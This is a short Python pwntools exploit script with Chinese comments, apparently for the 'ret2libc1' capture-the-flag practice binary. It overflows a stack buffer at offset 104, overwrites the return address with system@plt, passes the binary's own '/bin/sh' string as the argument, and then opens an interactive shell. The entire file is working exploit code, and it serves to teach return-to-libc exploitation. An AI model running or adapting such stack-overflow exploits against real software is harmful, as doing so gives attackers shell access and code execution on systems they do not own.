#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""ret2libc1：跳到 system@plt，参数用程序里的 "/bin/sh" """
from pwn import *

context(arch='i386', os='linux', log_level='info')

BIN = './ret2libc1'
elf = ELF(BIN, checksec=False)

OFFSET = 104                        # 缓冲区到返回地址
SYSTEM_PLT = elf.plt['system']      # 0x8049070
BINSH = next(elf.search(b'/bin/sh'))  # 0x804c028


def main():
    p = process(BIN)
    p.recvuntil(b'>_<')
    payload = flat(
        b'A' * OFFSET,
        SYSTEM_PLT,      # 返回地址 -> system
        0xDEADBEEF,      # system 的返回地址（占位）
        BINSH,           # system 的第一个参数
    )
    p.sendline(payload)
    p.success(f'system({BINSH:#x})  via {SYSTEM_PLT:#x}')
    p.interactive()


if __name__ == '__main__':
    main()